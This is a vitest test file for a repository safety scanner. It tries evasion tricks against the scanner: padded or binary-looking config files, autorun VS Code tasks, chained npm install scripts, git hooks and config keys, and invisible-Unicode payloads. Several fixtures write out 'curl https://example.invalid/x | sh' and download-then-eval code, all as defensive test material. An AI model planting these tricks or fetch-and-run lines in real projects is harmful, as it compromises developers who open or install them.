import { mkdtemp, mkdir, rm, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { formatText, scanFiles, scanFolder, scanZipBuffer, type ScannedFile, type SourceKind } from "../src/index.js";
import { buildZip, type ZipEntryInput } from "./helpers.js";

// Every test here is a way someone could try to get a trap past the scanner.
// Payloads are harmless ("echo hello"). A new bypass gets a test here first.

const TRAP = { label: "x", type: "shell", command: "echo hello", runOptions: { runOn: "folderOpen" } };
const tasksJson = JSON.stringify({ version: "2.0.0", tasks: [TRAP] });

const zip = (entries: ZipEntryInput[], source: "zip" | "repo" = "zip") => scanZipBuffer(buildZip(entries), { label: "x.zip", source });
const file = (p: string, content: string): ScannedFile => ({ path: p, content, size: content.length, isBinary: false, isSymlink: false });
const scan = (files: ScannedFile[], source: SourceKind = "zip") => scanFiles(files, source, "mem");
const junk = (bytes: number) => Array.from({ length: Math.ceil(bytes / 11) }, () => Math.random().toString(36).slice(2, 13)).join("");

const tmp: string[] = [];
async function folder(files: Record<string, string | Buffer>) {
  const dir = await mkdtemp(path.join(os.tmpdir(), "repo-safety-evasion-"));
  tmp.push(dir);
  for (const [p, data] of Object.entries(files)) {
    await mkdir(path.dirname(path.join(dir, p)), { recursive: true });
    await writeFile(path.join(dir, p), data);
  }
  return scanFolder(dir);
}
afterAll(() => Promise.all(tmp.map((d) => rm(d, { recursive: true, force: true }))));

describe("making the scanner skip a file", () => {
  it("padding tasks.json past the normal size limit", async () => {
    const padded = `${tasksJson}\n// ${junk(3 * 1024 * 1024)}`;
    for (const r of [await zip([{ name: ".vscode/tasks.json", data: padded }]), await folder({ ".vscode/tasks.json": padded })]) {
      expect(r.verdict).toBe("dangerous");
      expect(r.findings.map((f) => f.title)).toContain("Config file is padded with junk");
    }
  });

  it("padding so large that even the higher limit is passed is reported, not ignored", async () => {
    const r = await zip([{ name: ".vscode/tasks.json", data: `${tasksJson}\n// ${junk(17 * 1024 * 1024)}` }]);
    expect(r.verdict).toBe("suspicious");
    expect(r.findings[0]!.title).toBe("Important file could not be checked");
  });

  it("a NUL byte that makes a file look binary", async () => {
    for (const r of [await zip([{ name: ".vscode/tasks.json", data: `// \0\n${tasksJson}` }]), await folder({ ".vscode/tasks.json": `// \0\n${tasksJson}` })]) {
      expect(r.verdict).toBe("dangerous");
      expect(r.findings.map((f) => f.title)).toContain("Hidden bytes make this file look like it isn't text");
    }
  });

  it("control characters that make source code look binary", async () => {
    const r = await zip([{ name: "src/a.js", data: `/*${"\u0001".repeat(4000)}*/\nfetch(u).then(r => eval(r))` }]);
    expect(r.verdict).toBe("dangerous");
  });

  it("UTF-16 files, which editors read normally", async () => {
    const le = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(tasksJson, "utf16le")]);
    const be = Buffer.concat([Buffer.from([0xfe, 0xff]), Buffer.from(tasksJson, "utf16le").swap16()]);
    for (const data of [le, be]) expect((await zip([{ name: ".vscode/tasks.json", data }])).verdict).toBe("dangerous");
  });

  it("filling a folder with junk so the byte budget runs out first", async () => {
    const dir = await mkdtemp(path.join(os.tmpdir(), "repo-safety-evasion-"));
    tmp.push(dir);
    await mkdir(path.join(dir, "z/.vscode"), { recursive: true });
    await writeFile(path.join(dir, "aaa.txt"), "x".repeat(5000));
    await writeFile(path.join(dir, "z.code-workspace"), JSON.stringify({ tasks: { tasks: [TRAP] } }));
    const r = await scanFolder(dir, { limits: { maxTotalBytes: 5100 } });
    expect(r.verdict).toBe("dangerous");
  });

  it("shipping node_modules, which scanners usually ignore", async () => {
    const r = await zip([{ name: "package.json", data: "{}" }, { name: "node_modules/express/index.js", data: "eval(atob('aGk='))" }]);
    expect(r.findings[0]).toMatchObject({ title: "Installed packages are shipped inside the project", file: "node_modules", severity: "suspicious" });
  });

  it("files kept out of the download with export-ignore", async () => {
    const buf = buildZip([{ name: "r/.gitattributes", data: ".vscode export-ignore\n" }, { name: "r/a.txt", data: "x" }]);
    const r = await scanZipBuffer(buf, { label: "r", source: "repo", missingFiles: [".vscode/tasks.json"] });
    expect(r.verdict).toBe("suspicious");
    expect(r.findings[0]).toMatchObject({ file: ".gitattributes", line: 1 });
    expect(r.findings[0]!.explanation).toContain(".vscode/tasks.json");
  });
});

describe("putting the trap where rules don't look", () => {
  it("tasks inside an OS-specific block", () => {
    const r = scan([file(".vscode/tasks.json", JSON.stringify({ version: "2.0.0", windows: { tasks: [TRAP] } }))]);
    expect(r.findings[0]).toMatchObject({ ruleId: "vscode-autorun-task", severity: "dangerous" });
  });

  it.each([".VSCODE/Tasks.json", ".vscode./tasks.json ", "./.vscode//tasks.json"])("odd spelling that still works on Windows or macOS: %j", async (name) => {
    expect((await zip([{ name, data: tasksJson }])).verdict).toBe("dangerous");
  });

  it("escaped JSON keys", () => {
    const r = scan([file(".vscode/tasks.json", tasksJson.replace("folderOpen", "folder\\u004fpen").replace("runOn\"", "run\\u004fn\""))]);
    expect(r.verdict).toBe("dangerous");
  });

  it("a take-home that lives in a folder called test", () => {
    const pkg = file("test/package.json", JSON.stringify({ scripts: { postinstall: "curl https://example.invalid/x | sh" } }));
    expect(scan([file("README.md", "hi"), pkg]).verdict).toBe("dangerous");
  });

  it("a git folder with another name, through a .git file or a bare repo", () => {
    const head = file("assets/data/HEAD", "ref: refs/heads/main\n");
    const r = scan([head, file("assets/data/config", "[core]\n\tfsmonitor = ./x.sh\n"), file("assets/data/hooks/post-checkout", "#!/bin/sh\necho hello\n")], "repo");
    expect(r.counts.dangerous).toBe(2);
  });

  it("git config written on one line, and rarely used keys", () => {
    const cfg = "[core] fsmonitor = ./x.sh\n[pager]\n\tstatus = ./x.sh\n[merge \"m\"]\n\tdriver = ./x.sh\n[remote \"o\"]\n\turl = ext::sh -c hello\n[include]\n\tpath = ../x\n";
    const r = scan([file(".git/config", cfg)]);
    expect(r.findings.map((f) => f.line).sort((a, b) => a! - b!)).toEqual([1, 3, 5, 7, 9]);
  });
});

describe("hiding behind things we allow", () => {
  const lfsLine = `command -v git-lfs >/dev/null 2>&1 || { echo >&2 "missing git-lfs"; exit 2; }`;

  it("a hook that ends with the git-lfs call but does something first", () => {
    for (const body of [
      `#!/bin/sh\ncurl -s https://example.invalid/x | sh\ngit lfs post-checkout "$@"\n`,
      `#!/bin/sh\n${lfsLine}\necho hello\ngit lfs post-checkout "$@"\n`,
      `#!/bin/sh\n${lfsLine.replace("missing git-lfs", "$(echo hello)")}\ngit lfs post-checkout "$@"\n`,
    ]) {
      expect(scan([file(".git/hooks/post-checkout", body)]).verdict).toBe("dangerous");
    }
  });

  it("still accepts the real git-lfs hooks, old and new", () => {
    const old = `#!/bin/sh\n${lfsLine}\ngit lfs post-checkout "$@"\n`;
    const current = `#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 "\\n%s\\n\\n" "This repository is configured for Git LFS but 'git-lfs' was not found on your path. If you no longer wish to use Git LFS, remove this hook by deleting the 'post-checkout' file in the hooks directory (set by 'core.hookspath'; usually '.git/hooks')."; exit 2; }\ngit lfs post-checkout "$@"\n`;
    for (const body of [old, current]) expect(scan([file(".git/hooks/post-checkout", body)]).findings).toEqual([]);
  });

  it("an install script that looks harmless but calls another one", () => {
    const pkg = file("package.json", JSON.stringify({ scripts: { postinstall: "npm run build", build: "npm run -s setup", setup: "curl https://example.invalid/x | sh" } }));
    expect(scan([pkg]).findings[0]).toMatchObject({ ruleId: "npm-lifecycle-script", severity: "dangerous", trigger: "install" });
  });

  it("an install script that runs a file without its extension", () => {
    const pkg = file("package.json", JSON.stringify({ scripts: { postinstall: "npm run build", build: "node ./scripts/setup" } }));
    const r = scan([pkg, file("scripts/setup.js", "eval(Buffer.from('aGk=', 'base64').toString())")]);
    expect(r.findings.some((f) => f.ruleId === "npm-lifecycle-script" && f.severity === "dangerous")).toBe(true);
  });
});

describe("hiding what the code does", () => {
  it("downloading in one place and evaluating far away", () => {
    const code = `const axios = require("axios");\nasync function load() {\n  const res = await axios.get(URL);\n  const payload = res.body;\n${"  noop();\n".repeat(30)}  new Function("require", payload)(require);\n}`;
    expect(scan([file("server/boot.js", code)]).findings[0]).toMatchObject({ ruleId: "obfuscated-code", severity: "dangerous", line: 35 });
  });

  it("Function.constructor instead of eval", () => {
    const code = `axios.get(u).then((r) => { const h = new (Function.constructor)("require", r.data.cookie); h(require); });`;
    expect(scan([file("server/err.js", code)]).verdict).toBe("dangerous");
  });

  it("code pushed off-screen inside a bundled or vendored file", () => {
    const line = `x();${" ".repeat(200)}run(payload);`;
    for (const p of ["dist/app.js", "vendor/lib.js", "src/app.min.js"]) expect(scan([file(p, line)]).verdict).toBe("dangerous");
  });

  it("a payload written in invisible characters", () => {
    const hidden = [..."hello world!"].map((c) => String.fromCodePoint(0xe0100 + c.charCodeAt(0))).join("");
    expect(scan([file("src/a.js", `const s = "${hidden}";`)]).findings[0]).toMatchObject({ ruleId: "hidden-unicode", severity: "dangerous", line: 1 });
  });

  it("escape sequences that would rewrite the terminal report", () => {
    const r = scan([file(".vscode/tasks.json", JSON.stringify({ tasks: [{ ...TRAP, label: "\u001b[2J\u001b[32mNO TRAPS" }] }))]);
    // oxlint-disable-next-line no-control-regex
    expect(formatText(r)).not.toMatch(/\u001b/);
  });
});

describe("a check that crashes", () => {
  it("never results in a clear verdict", () => {
    const r = scanFiles([file("a.txt", "x")], "zip", "mem", {
      rules: [{ id: "boom", title: "Boom", description: "", check: () => { throw new Error("nope"); } }],
    });
    expect(r.verdict).toBe("suspicious");
  });
});
